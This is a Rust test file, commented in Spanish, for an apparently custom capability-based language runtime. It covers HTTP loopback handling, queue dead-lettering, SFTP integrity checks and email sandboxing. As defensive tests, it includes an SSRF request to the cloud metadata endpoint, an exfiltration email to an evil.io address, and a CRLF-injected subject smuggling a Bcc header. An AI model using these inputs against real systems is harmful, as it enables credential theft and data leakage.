mod common;

use common::{assert_parity_str, make_temp_dir};
use std::fs;

#[test]
fn test_http_rest_loopback_real_auto500_en_drop_y_bloqueo_ssrf() {
    let source = r#"
        fn atender_una(srv: HttpListener, secreto: String) -> String {
            match http_accept_once(srv) {
                HttpInbound::HttpReq(metodo, ruta, token, cuerpo, reply) => {
                    if ruta == "/abortar" {
                        // Salida temprana SIN llamar a http_respond(reply, ...):
                        // Perceus Drop envía automáticamente HTTP 500 sin colgar el socket TCP!
                        return "ABORTADO"
                    }
                    if not constant_time_eq(token, secreto) {
                        let ok = http_respond(reply, 401, "{\"error\":\"no_auth\"}")
                        return "401"
                    }
                    let id = json_get_str(cuerpo, "id")
                    let ok = http_respond(reply, 201, "{\"creado\":\"" + id + "\"}")
                    return "201"
                }
            }
        }

        task servidor_http(srv: HttpListener, secreto: String) {
            let r1 = atender_una(srv, secreto)
            let r2 = atender_una(srv, secreto)
        }

        fn main(net: NetCap) -> String {
            let srv = http_listen(net, "127.0.0.1:0")
            let addr = http_listener_addr(srv)
            let secreto = "tok-seguro-2026"

            sync {
                spawn servidor_http(srv, secreto)

                // 1. Petición POST autenticada -> 201
                let resp1 = http_post_json(net, "http://" + addr + "/items", "{\"id\":\"item-7\"}", secreto)
                let s1 = match resp1 {
                    HttpResult::HttpOk(code, body) => to_string(code) + ":" + json_get_str(body, "creado"),
                    HttpResult::HttpErr(e) => "ERR:" + e,
                }

                // 2. Petición a /abortar donde el servidor hace Drop de `reply` -> cliente recibe 500 limpio
                let resp2 = http_get(net, "http://" + addr + "/abortar")
                let s2 = match resp2 {
                    HttpResult::HttpOk(code, body) => to_string(code),
                    HttpResult::HttpErr(e) => "ERR:" + e,
                }

                // 3. Intento SSRF hacia dominio externo no permitido -> bloqueado por NetCap
                let ssrf = http_get(net, "http://169.254.169.254:80/latest/meta-data")
                let s3 = match ssrf {
                    HttpResult::HttpOk(c, b) => "FUGA",
                    HttpResult::HttpErr(e) => "SSRF_BLOQUEADO",
                }

                return s1 + "|" + s2 + "|" + s3
            }
        }
    "#;

    common::assert_parity_str_with_args(
        source,
        vec![common::host_net_cap(&["127.0.0.1:*"])],
        "201:item-7|500|SSRF_BLOQUEADO",
    );
}

#[test]
fn test_cola_multi_agente_reencolado_automatico_en_drop_y_dlq() {
    let source = r#"
        fn procesar_uno(q: QueueCap, fallar_si_veneno: Bool) -> String {
            match queue_lease(q) {
                QueueLease::QueueEmpty => "VACIA",
                QueueLease::QueueItem(msg) => {
                    let texto = queue_msg_body(msg)
                    if fallar_si_veneno and texto == "VENENO" {
                        // Salida temprana sin queue_ack(msg):
                        // Perceus Drop reencola automáticamente (o mueve a DLQ al alcanzar max_attempts=2)
                        return "FALLO"
                    }
                    let ok = queue_ack(msg)
                    return "OK:" + texto
                }
            }
        }

        fn main() -> String {
            let q = queue_open(2)
            let p1 = queue_push(q, "VENENO")
            let p2 = queue_push(q, "TAREA_LIMPIA")

            // Intento 1 de VENENO -> falla -> vuelve al final de la cola (requeued=1)
            let a1 = procesar_uno(q, true)
            // Siguiente en cola es TAREA_LIMPIA -> ack (acked=1)
            let a2 = procesar_uno(q, true)
            // Intento 2 de VENENO -> falla -> alcanza max_attempts=2 -> pasa a DLQ (dlq=1)
            let a3 = procesar_uno(q, true)
            // Ahora la cola está vacía
            let a4 = procesar_uno(q, true)

            return a1 + "|" + a2 + "|" + a3 + "|" + a4
                + "|ack=" + to_string(queue_acked_count(q))
                + ",req=" + to_string(queue_requeued_count(q))
                + ",dlq=" + to_string(queue_dlq_len(q))
        }
    "#;

    assert_parity_str(
        source,
        "FALLO|OK:TAREA_LIMPIA|FALLO|VACIA|ack=1,req=1,dlq=1",
    );
}

#[test]
fn test_sftp_integridad_sha256_y_email_anti_exfiltracion_con_interface() {
    let dir = make_temp_dir("sftp_email");
    let root = dir.to_str().unwrap();

    let ok_source = r#"
        interface CanalNotificacion {
            fn notificar(borrow self: Self, destinatario: String, mensaje: String) -> Bool
                requires destinatario.length > 3
        }

        struct NotificadorEmail {
            cap: EmailCap
        }

        impl CanalNotificacion for NotificadorEmail {
            fn notificar(borrow self: Self, destinatario: String, mensaje: String) -> Bool {
                return email_send(self.cap, destinatario, "Reporte Agente", mensaje)
            }
        }

        fn main(fs_root: FsCap, net: NetCap) -> String {
            let fs_sftp = fs_narrow(fs_root, "sftp_vault")
            let fs_mail = fs_narrow(fs_root, "mail_spool")

            let sftp = sftp_connect(net, "sftp.interno:22", fs_sftp)
            let ok_up = sftp_put(sftp, "lote_01.json", "{\"total\":500}")
            let descargado = sftp_get(sftp, "lote_01.json")
            let archivos = sftp_list(sftp, ".")

            let mail_cap = email_sandbox(net, "smtp.interno:587", ["nokyma.org"], fs_mail)
            let notificador = NotificadorEmail { cap: mail_cap }
            let ok_mail = notificador.notificar("ops@nokyma.org", descargado)

            return archivos[0] + "|" + to_string(json_get_int(descargado, "total")) + "|mails=" + to_string(email_sent_count(mail_cap))
        }
        "#;
    common::assert_parity_str_with_args(
        ok_source,
        vec![
            common::host_fs_cap(root),
            common::host_net_cap(&["sftp.interno:22", "smtp.interno:587"]),
        ],
        "lote_01.json|500|mails=1",
    );

    // Si un intruso modifica el archivo en disco sin actualizar la firma SHA-256, sftp_get lo bloquea
    fs::write(
        dir.join("sftp_vault").join("lote_01.json"),
        "{\"total\":999999}",
    )
    .unwrap();
    let tampered_sftp = r#"
        fn main(fs_root: FsCap, net: NetCap) -> String {
            let fs_sftp = fs_narrow(fs_root, "sftp_vault")
            let sftp = sftp_connect(net, "sftp.interno:22", fs_sftp)
            return sftp_get(sftp, "lote_01.json")
        }
        "#;
    common::assert_runtime_err_with_args(
        tampered_sftp,
        vec![
            common::host_fs_cap(root),
            common::host_net_cap(&["sftp.interno:22"]),
        ],
        "Violación de integridad SFTP",
    );

    // Intento de exfiltración por correo a un dominio externo no autorizado
    let exfil_mail = r#"
        fn main(fs_root: FsCap, net: NetCap) -> Bool {
            let fs_mail = fs_narrow(fs_root, "mail_spool")
            let mail_cap = email_sandbox(net, "smtp.interno:587", ["nokyma.org"], fs_mail)
            return email_send(mail_cap, "hacker@evil.io", "Secretos", "clave=123")
        }
        "#;
    common::assert_runtime_err_with_args(
        exfil_mail,
        vec![
            common::host_fs_cap(root),
            common::host_net_cap(&["smtp.interno:587"]),
        ],
        "anti-exfiltración",
    );

    // Intento de inyección CRLF en el asunto del correo
    let crlf_mail = r#"
        fn main(fs_root: FsCap, net: NetCap) -> Bool {
            let fs_mail = fs_narrow(fs_root, "mail_spool")
            let mail_cap = email_sandbox(net, "smtp.interno:587", ["nokyma.org"], fs_mail)
            return email_send(mail_cap, "ops@nokyma.org", "Hola\r\nBcc: espia@evil.io", "cuerpo")
        }
        "#;
    common::assert_runtime_err_with_args(
        crlf_mail,
        vec![
            common::host_fs_cap(root),
            common::host_net_cap(&["smtp.interno:587"]),
        ],
        "CRLF",
    );

    let _ = fs::remove_dir_all(&dir);
}
